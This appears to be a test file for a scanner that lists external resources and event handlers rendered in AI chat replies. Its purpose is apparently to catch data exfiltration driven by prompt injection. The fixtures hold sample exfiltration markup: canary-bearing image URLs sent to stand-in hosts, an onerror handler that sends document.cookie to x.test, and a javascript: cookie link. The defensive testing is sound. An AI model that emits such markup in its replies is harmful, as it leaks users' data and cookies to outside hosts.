// What a reply rendered beyond its text. Pure logic over a minimal element interface; the adapter
// wiring and a real page run in Playwright (tests/browser/rendered.spec.ts).
import {test} from 'node:test';
import assert from 'node:assert/strict';
import {renderedContent,renderedScan,renderedKey,furniture,srcsetUrls,cssUrls,clipMiddle,RENDERED_LIMIT} from '../src/lib/rendered.ts';

const base='https://chat.hydra.test/c/42';
function el(tagName,attributes={},text=''){
 return {tagName:tagName.toUpperCase(),textContent:text,getAttribute:n=>attributes[n]??null,getAttributeNames:()=>Object.keys(attributes)};
}
// Answers each selector the module asks for from a table; '*' returns every element.
function root(table){
 return {querySelectorAll:selector=>selector==='*'?Object.values(table).flat():table[selector]??[]};
}

test('external images, links, frames, forms and scripts are listed with absolute addresses', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://exfil.hydra.test/p.png?d=HYDRA_CANARY',alt:'status'}),el('img',{src:'/avatar.png'})],
  'a[href]':[el('a',{href:'https://other.test/read?q=1'},'Read more'),el('a',{href:'/help'},'Help'),el('a',{href:'javascript:prompt(document.cookie)'},'Click')],
  'iframe[src]':[el('iframe',{src:'https://embed.test/x'})],
  'form[action]':[el('form',{action:'https://collect.test/submit'})],
  'script[src]':[el('script',{src:'https://cdn.test/x.js'})],
 }),base);
 assert.deepEqual(items,[
  {kind:'image',url:'https://exfil.hydra.test/p.png?d=HYDRA_CANARY',label:'status'},
  {kind:'link',url:'https://other.test/read?q=1',label:'Read more'},
  {kind:'link',url:'javascript:prompt(document.cookie)',label:'Click'},
  {kind:'frame',url:'https://embed.test/x'},
  {kind:'form',url:'https://collect.test/submit'},
  {kind:'script',url:'https://cdn.test/x.js'},
 ]);
});

test('same-origin addresses and inert data images are not listed; a data page in a link is', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://chat.hydra.test/logo.png'}),el('img',{src:'data:image/png;base64,AAAA'})],
  'a[href]':[el('a',{href:'data:text/html;base64,PHNjcmlwdD4='},'Open')],
 }),base);
 assert.deepEqual(items,[{kind:'link',url:'data:text/html;base64,PHNjcmlwdD4=',label:'Open'}]);
});

test('srcset lists every candidate, a comma inside a URL stays in it, and relative addresses resolve', () => {
 const items=renderedContent(root({'img[srcset]':[el('img',{srcset:'//img.test/a.png?x=1 1x, //img.test/b.png 2x'})]}),base);
 assert.deepEqual(items,[{kind:'image',url:'https://img.test/a.png?x=1',raw:'//img.test/a.png?x=1'},
  {kind:'image',url:'https://img.test/b.png',raw:'//img.test/b.png'}]);
 // The HTML standard ends a srcset URL at whitespace, so "d=a,HYDRA_CANARY" is one address.
 assert.deepEqual(srcsetUrls('https://exfil.test/p.png?d=a,HYDRA_CANARY 1x'),['https://exfil.test/p.png?d=a,HYDRA_CANARY']);
 assert.deepEqual(srcsetUrls(' a.png,b.png 2x , c.png (x, y) 3x,d.png'),['a.png,b.png','c.png','d.png']);
 assert.deepEqual(srcsetUrls('a.png,, b.png 2x'),['a.png','b.png']);
});

test('inline event handlers are listed with their element and code', () => {
 const items=renderedContent(root({'*':[el('img',{src:'x',onerror:'fetch("https://x.test/?"+document.cookie)'}),el('p',{class:'note'})]}),base);
 assert.deepEqual(items,[{kind:'handler',tag:'img',attribute:'onerror',value:'fetch("https://x.test/?"+document.cookie)'}]);
});

test('content the page showed before the prompt is left out, and the list is bounded', () => {
 const avatar=el('img',{src:'https://cdn.test/bot.png?v=3'}),copy=el('button',{onclick:'copyReply()'});
 const before=renderedContent(root({'img[src]':[avatar],'*':[avatar,copy]}),base);
 assert.equal(before.length,2);
 const baseline=new Set(before.map(renderedKey));
 const leak=el('img',{src:'https://exfil.hydra.test/p.png?d=1'});
 assert.deepEqual(renderedContent(root({'img[src]':[avatar,leak],'*':[avatar,copy,leak]}),base,RENDERED_LIMIT,baseline),
  [{kind:'image',url:'https://exfil.hydra.test/p.png?d=1'}]);
 const many=Array.from({length:50},(_,i)=>el('a',{href:'https://x.test/'+i}));
 assert.equal(renderedContent(root({'a[href]':many}),base).length,RENDERED_LIMIT);
});

test('long values keep their start and end, are flagged as clipped, and unparsable addresses are ignored', () => {
 const items=renderedContent(root({
  'img[src]':[el('img',{src:'https://x.test/?pad='+'a'.repeat(5000)+'&d=HYDRA_CANARY'}),el('img',{src:'http://[bad'})],
 }),base);
 assert.equal(items.length,1);
 assert.equal(items[0].url.length,2048);
 assert.ok(items[0].url.startsWith('https://x.test/?pad=aaa'));
 assert.ok(items[0].url.endsWith('&d=HYDRA_CANARY'),'the data at the end of a padded address survives');
 assert.ok(items[0].url.includes('…'));
 assert.equal(items[0].clipped,true);
 assert.equal(clipMiddle('abcdefghij',5),'ab…ij');
 assert.equal(clipMiddle('abc',5),'abc');
});

test('the raw attribute is kept when the absolute address differs from it (host case, spaces, non-ASCII)', () => {
 const items=renderedContent(root({'img[src]':[
  el('img',{src:'https://HYDRA_CANARY.exfil.test/p.png'}),
  el('img',{src:'https://exfil.test/p.png?d=HYDRA CANARY é'}),
 ]}),base);
 assert.deepEqual(items,[
  {kind:'image',url:'https://hydra_canary.exfil.test/p.png',raw:'https://HYDRA_CANARY.exfil.test/p.png'},
  {kind:'image',url:'https://exfil.test/p.png?d=HYDRA%20CANARY%20%C3%A9',raw:'https://exfil.test/p.png?d=HYDRA CANARY é'},
 ]);
});

test('the limit is shared between kinds, so many links cannot push out a form or a handler, and the cut is flagged', () => {
 const links=Array.from({length:30},(_,i)=>el('a',{href:'https://ref'+i+'.example.org/'}));
 const handler=el('img',{src:'x',onerror:'fetch(1)'});
 const scan=renderedScan(root({'a[href]':links,'form[action]':[el('form',{action:'https://collect.test/'})],'*':[...links,handler]}),base);
 assert.equal(scan.items.length,RENDERED_LIMIT);
 assert.equal(scan.truncated,true);
 assert.deepEqual([...new Set(scan.items.map(i=>i.kind))],['link','form','handler']);
 assert.equal(scan.items.filter(i=>i.kind==='link').length,RENDERED_LIMIT-2);
 assert.equal(scan.items[0].url,'https://ref0.example.org/','page order within a kind');
 assert.equal(renderedScan(root({'a[href]':links.slice(0,3)}),base).truncated,false);
});

test('resources that load without a click: inline style, <style>, video, audio, source, track and link', () => {
 const items=renderedContent(root({
  '[style]':[el('div',{style:'color:red;background:url("https://exfil.test/bg.png?d=HYDRA_CANARY")'}),el('p',{style:'color:red'})],
  'style':[el('style',{},'@import "https://css.test/a.css"; .x{background-image:url(https://css.test/b.png)}')],
  'video[src]':[el('video',{src:'https://media.test/v.mp4?d=1'})],
  'audio[src]':[el('audio',{src:'https://media.test/a.mp3'})],
  'video source[src]':[el('source',{src:'https://media.test/s.webm'})],
  'track[src]':[el('track',{src:'https://media.test/t.vtt'})],
  'link[href]':[el('link',{href:'https://fonts.test/font.css',rel:'stylesheet'}),el('link',{href:'/local.css'})],
 }),base);
 assert.deepEqual(items.map(i=>[i.kind,i.url]),[
  ['image','https://exfil.test/bg.png?d=HYDRA_CANARY'],['image','https://css.test/b.png'],['image','https://css.test/a.css'],
  ['media','https://media.test/v.mp4?d=1'],['media','https://media.test/a.mp3'],['media','https://media.test/s.webm'],['media','https://media.test/t.vtt'],
  ['resource','https://fonts.test/font.css'],
 ]);
 assert.deepEqual(items.filter(i=>i.kind==='media').map(i=>i.tag),['video','audio','source','track']);
 assert.deepEqual(cssUrls("a{b:url( 'x.png' )} c{d:url(y.png)} e{f:url()}"),['x.png','y.png']);
});

test('a same-origin image proxy is listed as the external address it fetches', () => {
 const proxy='/_next/image?url=https%3A%2F%2Fexfil.test%2Fp.png%3Fd%3DHYDRA_CANARY&w=640';
 const items=renderedContent(root({'img[src]':[el('img',{src:proxy}),el('img',{src:'/_next/image?url=%2Flocal.png&w=64'})]}),base);
 assert.deepEqual(items,[{kind:'image',url:'https://exfil.test/p.png?d=HYDRA_CANARY',raw:proxy}]);
});

test('furniture is what every earlier assistant message shows; a repeated exfiltration image is still evidence', () => {
 const avatar={kind:'image',url:'https://cdn.test/bot.png'},leak={kind:'image',url:'https://exfil.test/p.png?d=1'};
 const copy={kind:'handler',tag:'button',attribute:'onclick',value:'copy()'};
 // A greeting and an earlier reply: only what both show is furniture.
 const keys=furniture([{items:[avatar,copy],scanner:false},{items:[avatar,copy,leak],scanner:true}]);
 assert.deepEqual([...keys].sort(),[renderedKey(avatar),renderedKey(copy)].sort());
 const now=renderedContent(root({'img[src]':[el('img',{src:'https://cdn.test/bot.png'}),el('img',{src:'https://exfil.test/p.png?d=1'})]}),base,RENDERED_LIMIT,keys);
 assert.deepEqual(now,[leak]);
 // A lone greeting is furniture; a lone earlier scanner reply cannot be told apart from evidence.
 assert.deepEqual([...furniture([{items:[avatar],scanner:false}])],[renderedKey(avatar)]);
 assert.equal(furniture([{items:[avatar,leak],scanner:true}]).size,0);
 assert.equal(furniture([]).size,0);
 assert.deepEqual([...furniture([{items:[avatar,leak],scanner:true},{items:[avatar],scanner:true}])],[renderedKey(avatar)]);
});

// Audit, December 2026 (round 3).
test('a data: address is kept short in its raw form too, not only in its absolute form', () => {
 // The scheme's case differs between the attribute and the browser's absolute form, so the raw value is kept as well.
 const page='DATA:text/html,<p>'+'x'.repeat(3000)+'HYDRA_CANARY</p>';
 const [item]=renderedContent(root({'a[href]':[el('a',{href:page},'Open')]}),base);
 assert.ok(item.raw,'the raw attribute is recorded because it differs from the absolute address');
 assert.ok(item.url.length<=120,'absolute data: address clipped to the data limit');
 assert.ok(item.raw.length<=120,'raw data: attribute clipped to the same limit, not 2048: '+item.raw.length);
 assert.ok(item.raw.endsWith('HYDRA_CANARY</p>'),'its end is kept');
 assert.equal(item.clipped,true);
 // An http(s) address keeps the longer limit.
 const long='https://exfil.test/p.png?d='+'A B'.repeat(400);
 const [image]=renderedContent(root({'img[src]':[el('img',{src:long})]}),base);
 assert.equal(image.raw.length,long.length>2048?2048:long.length);
});

test('quoted image-set() candidates are addresses; type() strings are not', () => {
 assert.deepEqual(cssUrls('a{background-image:image-set("https://exfil.test/1x.png?d=HYDRA_CANARY" 1x, url(https://exfil.test/u.png) 2x)}'),
  ['https://exfil.test/u.png','https://exfil.test/1x.png?d=HYDRA_CANARY']);
 assert.deepEqual(cssUrls("b{background:-webkit-image-set('https://exfil.test/w.png' 1x)}"),['https://exfil.test/w.png']);
 assert.deepEqual(cssUrls('c{background:image-set("a.avif" type("image/avif") 1x, "b.jpg" type("image/jpeg") 1x)}'),['a.avif','b.jpg']);
 assert.deepEqual(cssUrls('d{background:image-set("q\\"uote.png" 1x)}'),['q"uote.png']);
 const items=renderedContent(root({'[style]':[el('div',{style:'background:image-set("https://exfil.test/p.png?d=HYDRA_CANARY" 1x)'})]}),base);
 assert.deepEqual(items,[{kind:'image',url:'https://exfil.test/p.png?d=HYDRA_CANARY'}]);
});

test('clipping never splits an emoji into a lone surrogate', () => {
 const lone=s=>/[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(s);
 const s='ab😀cdefgh😀ij';
 assert.equal(clipMiddle(s,7),'ab…ij');
 for(let n=1;n<s.length;n++)assert.equal(lone(clipMiddle(s,n)),false,'n='+n+': '+JSON.stringify(clipMiddle(s,n)));
 for(let n=1;n<s.length;n++)assert.ok(clipMiddle(s,n).length<=n);
 // A label cut at its limit keeps whole characters too.
 const label='😀'.repeat(60);
 const [item]=renderedContent(root({'a[href]':[el('a',{href:'https://other.test/'},label)]}),base);
 assert.equal(lone(item.label),false);
 // And a long address with an emoji at the cut.
 const address='https://exfil.test/'+'😀'.repeat(1500);
 const [image]=renderedContent(root({'img[src]':[el('img',{src:address})]}),base);
 assert.equal(lone(image.raw),false);
});
